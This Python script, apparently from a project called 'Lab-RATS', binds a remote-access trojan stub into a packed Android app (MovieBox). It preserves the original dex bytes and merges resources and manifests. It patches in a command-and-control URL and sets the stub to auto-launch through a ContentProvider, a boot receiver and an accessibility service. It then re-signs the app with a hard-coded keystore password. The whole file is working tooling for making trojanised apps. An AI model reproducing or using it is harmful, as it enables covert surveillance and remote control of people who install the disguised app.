#!/usr/bin/env python3
"""
bind_overlay.py — Lab-RATS fusion binder for PACKED target APKs (Tencent SecShell/Legu etc.)

Why this exists: the stock binder.py does a full apktool decode, which rebuilds classes.dex
from parsed sections only. SecShell-packed apps (e.g. MovieBox+) hide ~75 MB of their real
code in trailing data of the classes.dex ZIP entry, and a full rebuild silently DROPS it.

Strategy (overlay bind):
  * Decode target with `-n` (raw dex passthrough — not a single dex byte rewritten).
  * Payload (Lab-RATS stub, built by Gradle with final resource IDs) goes in as `smali_classes3`
    -> compiles to classes3.dex; afterwards we force classes*.dex back to ORIGINAL bytes.
  * Payload res merged (values entries appended; file-based payload entries renamed with a
    `rats_` prefix so IDs can be re-allocated after MovieBox's arsc entries without collision —
    aapt2 assigns new IDs sequentially, so payload names occupy fresh slots).
  * NO launcher smali hook (packed launchers have no smali): stub is started by
    Analytics_Provider (ContentProvider auto-launch) + SystemBoot receiver + a11y service.
  * Payload smali int resource constants (0x7f......) are REMAPPED after a first build:
    old payload id -> (payload public.xml) name -> (merged build) new id.

Usage:
  python3 bind_overlay.py --target MovieBox.apk [--url https://rats.deedaar.in] [--payload app-release.apk]
"""

import argparse
import os
import re
import shutil
import subprocess
import sys
import zipfile
import xml.etree.ElementTree as ET

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
PROJECT_DIR = os.path.dirname(SCRIPT_DIR)
sys.path.insert(0, SCRIPT_DIR)

import binder  # noqa: E402  (reuses merge/sanitize/apktool helpers from binder.py)

APKTOOL = None  # resolved in main via binder.get_apktool_cmd
RUN = 0


def log(m): binder.log_info(m)


def payload_id_name_map(payload_decoded_dir):
    """(type,name) -> id from payload's own public.xml (Gradle final IDs)."""
    pub = os.path.join(payload_decoded_dir, "res", "values", "public.xml")
    table = {}
    if os.path.exists(pub):
        root = ET.parse(pub).getroot()
        for e in root.findall("public"):
            t, n, i = e.get("type"), e.get("name"), e.get("id")
            if t and n and i:
                table[(t, n)] = int(i, 16)
    return table


def merged_id_name_map(apk_path):
    """(type,name) -> id via `aapt dump resources` on a built APK."""
    out = subprocess.run(["aapt", "dump", "resources", apk_path],
                         capture_output=True, text=True).stdout
    table = {}
    for m in re.finditer(r"\s(0x7f[0-9a-f]{6}) ([\w.]+):([\w.]+)/([^:]+):", out):
        table[(m.group(3), m.group(4).strip())] = int(m.group(1), 16)
    return table


def read_int_constants(path):
    ints = set()
    with open(path, encoding="utf-8", errors="ignore") as f:
        for line in f:
            m = re.search(r"(0x7f[0-9a-f]{6})", line)
            if m:
                ints.add(int(m.group(1), 16))
    return ints


def patch_smali_ids(smali_root, idmap):
    changed_files = 0
    changed_lines = 0
    for r, _d, files in os.walk(smali_root):
        for fn in files:
            if not fn.endswith(".smali"):
                continue
            p = os.path.join(r, fn)
            with open(p, encoding="utf-8", errors="ignore") as f:
                txt = f.read()
            hits = set(re.findall(r"0x7f[0-9a-f]{6}", txt))
            if not hits:
                continue

            def _sub(m):
                nonlocal changed_lines
                old = int(m.group(0), 16)
                new = idmap.get(old, old)
                if new != old:
                    changed_lines += 1
                return "0x%08x" % new

            new_txt = re.sub(r"0x7f[0-9a-f]{6}", _sub, txt)
            if new_txt != txt:
                with open(p, "w", encoding="utf-8") as f:
                    f.write(new_txt)
                changed_files += 1
    return changed_files, changed_lines


def main():
    global APKTOOL, RUN
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--payload", default=os.path.join(
        PROJECT_DIR, "app", "build", "outputs", "apk", "release", "app-release.apk"))
    ap.add_argument("--url", default=None)
    ap.add_argument("--run", type=int, default=0)
    a = ap.parse_args()
    RUN = a.run

    APKTOOL = binder.get_apktool_cmd(SCRIPT_DIR)
    work = os.path.join(SCRIPT_DIR, f"temp_overlay{'R' + str(RUN) if RUN else ''}")
    tdir = os.path.join(work, "target")
    pdir = os.path.join(work, "payload")
    outdir = os.path.join(SCRIPT_DIR, f"bind_output{'R' + str(RUN) if RUN else ''}")
    os.makedirs(outdir, exist_ok=True)
    if os.path.exists(work):
        shutil.rmtree(work)
    os.makedirs(work)

    binder.log_info("Overlay-decoding target with -s (raw dex passthrough)...")
    subprocess.run(APKTOOL + ["d", "-f", "-s", "-o", tdir, a.target], check=True,
                   stdout=subprocess.DEVNULL)
    binder.log_info("Decoding payload (full)...")
    subprocess.run(APKTOOL + ["d", "-f", "-o", pdir, a.payload], check=True,
                   stdout=subprocess.DEVNULL)

    # sanity: target decoded raw-dex?
    dexes_orig = sorted(f for f in os.listdir(tdir) if f.endswith(".dex"))
    if not dexes_orig:
        binder.log_err("Target has no root-level classes*.dex — -s decode failed?")
        sys.exit(2)
    binder.log_info(f"Original dex preserved untouched: {dexes_orig}")

    if a.url:
        binder.patch_c2_url(pdir, a.url)
        binder.patch_c2_url(tdir, a.url)

    payload_ids = payload_id_name_map(pdir)
    if len(payload_ids) < 50:
        binder.log_err(f"payload public.xml parse suspiciously small: {len(payload_ids)}")
        sys.exit(2)
    binder.log_info(f"Payload resource table: {len(payload_ids)} named ids")

    # payload smali -> smali_classes3
    dst = os.path.join(tdir, "smali_classes3")
    shutil.copytree(os.path.join(pdir, "smali"), dst)

    # ---- merge_resources with rats_ renaming ----
    old_mr = binder.merge_resources
    t_res = os.path.join(tdir, "res")
    rename_log = []

    class R:
        def __call__(self, payload_dir, target_dir):
            p_res = os.path.join(payload_dir, "res")
            tdir_abs = target_dir
            for r, _d, files in os.walk(p_res):
                rel_dir = os.path.relpath(r, p_res)
                if rel_dir.startswith("values"):
                    continue
                tsub = os.path.join(t_res, rel_dir)
                os.makedirs(tsub, exist_ok=True)
                for f in files:
                    src = os.path.join(r, f)
                    if os.path.exists(os.path.join(tsub, f)):
                        continue
                    newname = f
                    shutil.copy2(src, os.path.join(tsub, newname))
            # assets: copy payload assets over (per-file, target wins)
            pa = os.path.join(payload_dir, "assets")
            ta = os.path.join(tdir_abs, "assets")
            if os.path.isdir(pa):
                if not os.path.isdir(ta):
                    shutil.copytree(pa, ta)
                else:
                    for ar, _ad, af in os.walk(pa):
                        rel = os.path.relpath(ar, pa)
                        os.makedirs(os.path.join(ta, rel), exist_ok=True)
                        for f in af:
                            d2 = os.path.join(ta, rel, f)
                            if not os.path.exists(d2):
                                shutil.copy2(os.path.join(ar, f), d2)
            # values: plain append (names already labrats-specific? verify via payload public.xml)
            pv = os.path.join(p_res, "values")
            tv = os.path.join(t_res, "values")
            for f in os.listdir(pv):
                if f == "public.xml" or not f.endswith(".xml"):
                    continue
                t_xml = os.path.join(tv, f)
                if not os.path.exists(t_xml):
                    shutil.copy2(os.path.join(pv, f), t_xml)
                    continue
                try:
                    troot = ET.parse(t_xml).getroot()
                    def norm(c):
                        if c.tag == "item":
                            return (c.get("type"), c.get("name"))
                        return (c.tag, c.get("name"))
                    existing = {norm(c) for c in troot}
                    proot = ET.parse(os.path.join(pv, f)).getroot()
                    added = 0
                    for c in proot:
                        key = norm(c)
                        if key in existing:
                            # values collision: keep target's; remap will point payload at target's id
                            continue
                        troot.append(c)
                        existing.add(key)
                        added += 1
                    ET.indent(troot, space="    ")
                    ET.ElementTree(troot).write(t_xml, encoding="utf-8", xml_declaration=True)
                    binder.log_info(f"values/{f}: +{added} entries from payload")
                except Exception as e:
                    binder.log_warn(f"values merge notice {f}: {e}")
            # record renames for id remap: old (type,name) -> new name handled later by
            # scanning merged apk by NAME; we need the mapping when building the patch table.
            return rename_log

    binder.merge_resources = R()
    binder.merge_manifests(pdir, tdir)
    binder.merge_resources(pdir, tdir)
    renames = R.__call__.renames if hasattr(R, "renames") else rename_log
    binder.sanitize_manifest_and_resources(tdir)
    # payload AndroidManifest lives only in the merged tree now

    def build(out):
        r = subprocess.run(APKTOOL + ["b", "--keep-broken-res", tdir, "-o", out],
                           capture_output=True, text=True)
        if r.returncode != 0:
            binder.log_err("apktool b failed:\n" + (r.stdout or "")[-2500:] + (r.stderr or "")[-800:])
            sys.exit(3)
        return out

    import json
    rl = os.path.join(work, "rename_log.json")
    json.dump([[list(t1), list(t2)] for t1, t2 in rename_log], open(rl, "w"))

    # ---- build pass 1: discover final assigned ids ----
    b1 = build(os.path.join(outdir, "overlay_pass1.apk"))
    binder.log_info("Pass 1 built; computing resource id remap...")
    merged_map = merged_id_name_map(b1)
    if len(merged_map) < 1000:
        binder.log_err(f"merged resource dump suspiciously small ({len(merged_map)}) — check aapt dump parsing")
        sys.exit(2)

    # old payload id -> name -> (possibly renamed) merged name -> new id
    idmap = {}
    unresolved = []
    name2id = merged_map
    for (t, n), old in payload_ids.items():
        newn = n
        for (ot, on), (nt2, nn2) in rename_log:
            if ot == t and on == n:
                newn = nn2
                break
        key = (t, newn)
        if key in name2id:
            if name2id[key] != old:
                idmap[old] = name2id[key]
        else:
            unresolved.append((t, n))
    binder.log_info(f"id remap: {len(idmap)} constants change; unresolved payload ids: {len(unresolved)}")
    if unresolved[:5]:
        binder.log_warn("unresolved sample: " + str(unresolved[:5]))
    json.dump({"idmap": {f"{k:08x}": f"{v:08x}" for k, v in idmap.items()},
               "unresolved": [list(x) for x in unresolved]},
              open(os.path.join(work, "idmap.json"), "w"), indent=1)

    cf, cl = patch_smali_ids(dst, idmap)
    binder.log_info(f"smali patched: {cf} files / {cl} lines")

    # ---- build pass 2 (IDs stable: same inputs as pass1; patch only touched smali) ----
    b2 = build(os.path.join(outdir, "bound_overlay.apk"))

    # ---- post-process: force classes*.dex = original bytes; drop apktool extras ----
    final = os.path.join(outdir, "bound_overlay_final.apk")
    with zipfile.ZipFile(a.target) as zt, zipfile.ZipFile(b2) as zb, zipfile.ZipFile(final, "w") as zn:
        orig_dex = {n: zt.read(n) for n in zt.namelist() if n.endswith(".dex")}
        written = set()
        for item in zb.infolist():
            if item.filename.endswith(".dex"):
                base = os.path.basename(item.filename)
                if base in orig_dex:
                    zn.writestr(base, orig_dex[base])
                    written.add(base)
                    continue
                # keep injected classes3.dex etc as-is
                zn.writestr(item, zb.read(item.filename))
                written.add(base)
                continue
            bnm = os.path.basename(item.filename)
            if item.filename.startswith("META-INF/") and (
                    bnm.endswith((".SF", ".RSA", ".DSA", ".EC")) or bnm == "MANIFEST.MF"):
                continue
            zn.writestr(item, zb.read(item.filename))
        # any original dex not present in b2 (apktool -n may have dropped them): add back
        for n, blob in orig_dex.items():
            if os.path.basename(n) not in written:
                zn.writestr(os.path.basename(n), blob)
                binder.log_warn(f"restored dropped dex from original: {n}")

    aligned = os.path.join(outdir, "aligned_overlay.apk")
    subprocess.run(["zipalign", "-p", "-f", "4", final, aligned], check=True)
    signed = os.path.join(outdir, "MovieBox-rats-overlay.apk")
    ks = os.path.join(PROJECT_DIR, "lab-rats-keystore.jks")
    subprocess.run(["apksigner", "sign", "--ks", ks, "--ks-pass", "pass:lab-rats123",
                    "--ks-key-alias", "lab-rats-key", "--out", signed, aligned], check=True)
    binder.log_success(f"OVERLAY BOUND APK: {signed} ({os.path.getsize(signed)/1e6:.1f} MB)")


if __name__ == "__main__":
    main()
